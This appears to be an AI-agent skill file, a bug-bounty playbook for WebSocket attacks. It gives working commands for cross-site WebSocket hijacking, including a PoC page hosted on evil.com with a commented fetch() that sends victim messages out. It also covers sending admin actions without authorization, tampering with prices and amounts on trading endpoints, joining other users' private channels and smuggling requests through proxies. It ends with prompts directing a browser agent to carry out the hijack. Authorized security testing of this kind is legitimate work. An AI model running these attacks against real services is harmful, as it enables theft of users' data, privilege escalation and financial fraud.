---
name: hunt-websocket
description: Hunt WebSocket vulnerabilities — Cross-Site WebSocket Hijacking (CSWSH), missing authentication on WS handshake, message tampering, event authorization bypass, WS→HTTP request smuggling. Use when target has WebSocket endpoints (ws:// or wss://), real-time features, chat, live dashboard, or trading platforms.
sources: hackerone_public, portswigger_research
---
> ## READ COMPLETENESS (MANDATORY)
> This file may exceed the ~50 KB reader limit and be shown truncated.
> If the content below stops abruptly (or you cannot see the END-OF-SKILL
> marker at the bottom), continue reading from the cutoff via `offset`/`limit`
> until you reach that marker. Never test/payload/report before you have seen it.


# HUNT-WEBSOCKET — WebSocket Security

## Crown Jewel Targets

CSWSH (Cross-Site WebSocket Hijacking) without CSRF token = High (session data theft from any user).

**Highest-value chains:**
- **CSWSH → data exfil** — WS handshake uses cookies but no CSRF token → attacker page initiates WS as victim → receives real-time stream of victim's messages/data
- **No auth on WS messages** — HTTP auth present but WS messages not re-validated per-message → send privileged messages without auth
- **WS message tampering** — modify in-flight messages (price, user ID, amount) in real-time trading/financial apps
- **WS→HTTP smuggling** — malformed WebSocket frames confuse HTTP/1.1 reverse proxies → request smuggling
- **Event authorization bypass** — subscribe to channels/rooms for other users without permission check

---

## Phase 1 — Discover WebSocket Endpoints

```bash
# Grep JS files for WebSocket connections
grep -r "new WebSocket\|io.connect\|socket.io\|ws://" $RECON_BASE/$TARGET/ --include="*.js" 2>/dev/null | \
  grep -oE "(wss?://[^'\"]+|/[a-zA-Z0-9/_-]+socket[^'\"]*)" | sort -u

# Look for socket.io or WS endpoints in crawl
cat $RECON_BASE/$TARGET/urls.txt | grep -iE "socket|ws\b|websocket|stream|realtime|live|chat|events"

# HTTP upgrade headers
curl -sI https://$TARGET/ws 2>/dev/null | grep -i "upgrade\|websocket"
curl -sI https://$TARGET/socket.io/ 2>/dev/null | grep -i "upgrade"

# Port scan for non-standard WS ports
nmap -sV -p 8080,8443,9000,3000,3001 $TARGET 2>/dev/null | grep "open"
```

---

## Phase 2 — CSWSH (Cross-Site WebSocket Hijacking)

```bash
# Step 1: Check if WS handshake uses cookies for auth (no CSRF token)
# Open target in browser → DevTools → Network → WS tab
# Check handshake headers — if only Cookie: session=X → CSWSH candidate

# Step 2: Check if Origin header is validated
# Test with wrong origin
wscat -c "wss://$TARGET/ws" \
  --header "Origin: https://evil.com" \
  --header "Cookie: session=YOUR_SESSION"
# If connection accepted from evil.com origin → CSWSH confirmed

# Step 3: PoC HTML (host on evil.com, open while victim is logged in)
cat > /tmp/cswsh-poc.html << 'EOF'
<html><body>
<pre id="out"></pre>
<script>
var ws = new WebSocket("wss://TARGET/ws");
ws.onopen = function() {
  document.getElementById("out").textContent += "[+] Connected (as victim via CSWSH)\n";
  ws.send(JSON.stringify({type: "subscribe", channel: "user_notifications"}));
};
ws.onmessage = function(e) {
  document.getElementById("out").textContent += "MSG: " + e.data + "\n";
  // Exfil to attacker:
  // fetch("https://evil.com/log?d=" + encodeURIComponent(e.data));
};
ws.onerror = function(e) {
  document.getElementById("out").textContent += "ERR: " + e + "\n";
};
</script>
</body></html>
EOF
```

---

## Phase 3 — Missing Authentication on WS Messages

```bash
# Connect to WS without a session cookie
wscat -c "wss://$TARGET/ws"
# Send messages — do they get processed?
# {"type": "getUserData", "userId": 1}
# {"type": "getAdminPanel"}

# Connect with low-priv session, send high-priv messages
wscat -c "wss://$TARGET/ws" --header "Cookie: session=LOW_PRIV_SESSION"
# Then send admin action:
# {"action": "deleteUser", "userId": 999}
# {"action": "getSecretConfig"}
```

---

## Phase 4 — Message Tampering (Financial/Game targets)

```bash
# Intercept WS messages with Burp Suite (Proxy → WebSockets history)
# Modify in-transit:
# {"price": 100} → {"price": 0.01}
# {"amount": 1} → {"amount": 9999}
# {"userId": 123} → {"userId": 1} (admin)

# With wscat — replay modified messages
wscat -c "wss://$TARGET/trade" --header "Cookie: session=SESSION"
# Then type: {"action":"buy","amount":1,"price":0.01}
```

---

## Phase 5 — Event / Channel Authorization Bypass

```bash
# Socket.io room join without permission check
# Connect and subscribe to other users' private channels
wscat -c "wss://$TARGET/socket.io/?EIO=4&transport=websocket" \
  --header "Cookie: session=YOUR_SESSION"
# After connect, send:
# 42["join", {"room": "user_999_private"}]
# 42["subscribe", {"channel": "admin_events"}]

# Check if server rejects or accepts the subscription
# If accepted → receive other users' real-time events
```

---

## Phase 6 — WS → HTTP Request Smuggling

```bash
# Test with malformed WS frames that confuse reverse proxies
# Requires Burp Suite Pro with HTTP Request Smuggler extension

# Manual test: send HTTP request headers inside WS frame data
wscat -c "wss://$TARGET/ws" --header "Cookie: session=SESSION"
# Send: "GET /admin HTTP/1.1\r\nHost: target.com\r\n\r\n"
# If proxy interprets as HTTP request → smuggling possible
```

---

## Phase 7 — Socket.io Specific Checks

```bash
# Check socket.io version (older versions have auth bypass)
curl -s "https://$TARGET/socket.io/?EIO=4&transport=polling" | head -5

# Namespace enumeration
# Default: /
# Try: /admin, /internal, /api, /dashboard
wscat -c "wss://$TARGET/socket.io/?EIO=4&transport=websocket&nsp=/admin"

# Room/namespace without auth
curl -s "https://$TARGET/socket.io/?EIO=4&transport=polling&sid=FAKE"

# Check if handshake token is validated
curl -s "https://$TARGET/socket.io/?EIO=4&transport=polling" | \
  python3 -c "import sys,json; d=sys.stdin.read(); print(d)"
```

---

## Tools

```bash
# wscat — WebSocket CLI client
npm install -g wscat
wscat -c "wss://target.com/ws" --header "Cookie: session=TOKEN"

# websocat — alternative WS client
brew install websocat
websocat "wss://target.com/ws" --header "Cookie: session=TOKEN"

# Burp Suite — WebSockets history tab for intercept/replay/tamper
# Pwncat for WS → HTTP smuggling tests
```

---

## Chain Table

| WS finding | Chain to | Impact |
|-----------|----------|--------|
| CSWSH confirmed | Subscribe to victim's channels | Real-time data theft |
| No per-message auth | Send admin actions | Privilege escalation |
| Message tampering | Modify prices/amounts | Financial fraud |
| Channel auth bypass | Subscribe other users' private rooms | Mass data exfil |

---

## Browser-Use Automation

WebSocket vulnerabilities (especially CSWSH) require a real browser to validate because the WebSocket handshake must include the victim's cookies automatically. Use the headed browser:

### Test CSWSH (Cross-Site WebSocket Hijacking)
```bash
openswarm-browser \
  "Open a page on https://attacker.com that creates a WebSocket connection to \
   wss://target.com/ws. Check if the WebSocket handshake succeeds and messages \
   from the target's real-time feed are received by the attacker page. \
   Report whether cookies were auto-sent."
```

### Validate WS message injection
```bash
openswarm-browser \
  "Navigate to https://target.com/chat, send a message via the WebSocket, \
   then inject a crafted message directly on the WS connection. \
   Report if the injected message appears in the chat without proper auth."
```

### Multi-tab WS session test
```bash
openswarm-browser \
  "Open https://target.com in tab 1 (authenticated), then open https://target.com in tab 2. \
   Check if WebSocket messages from one tab are visible in the other tab's session. \
   Report the cross-tab message behavior."
```

> **Note:** The headed browser runs on `DISPLAY=:0`. For headless execution, set `DISPLAY=:99` or use Xvfb.

## Validation

- ✅ CSWSH: PoC HTML on evil.com receives victim's WS messages via browser auto-send cookies
- ✅ No auth: WS message processed without valid session
- ✅ Channel bypass: received messages from another user's private channel

**Severity:**
- CSWSH → session data theft: High
- No auth on admin WS actions: Critical
- Financial message tampering: Critical
- Channel subscription bypass: High
- CVSS 3.1: Critical (9.1 AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N) — no auth on admin WS actions
- CVSS 3.1: High (8.1 AV:N/AC:L/PR:N/UI:R/S:U/C:H/I:H/A:N) — CSWSH session theft
- CVSS 3.1: High (7.5 AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N) — channel subscription bypass

---

<!-- END-OF-SKILL v1.0 — If you cannot see this marker, you did NOT read the full file. Continue reading (offset/limit) until you reach it before any testing. -->


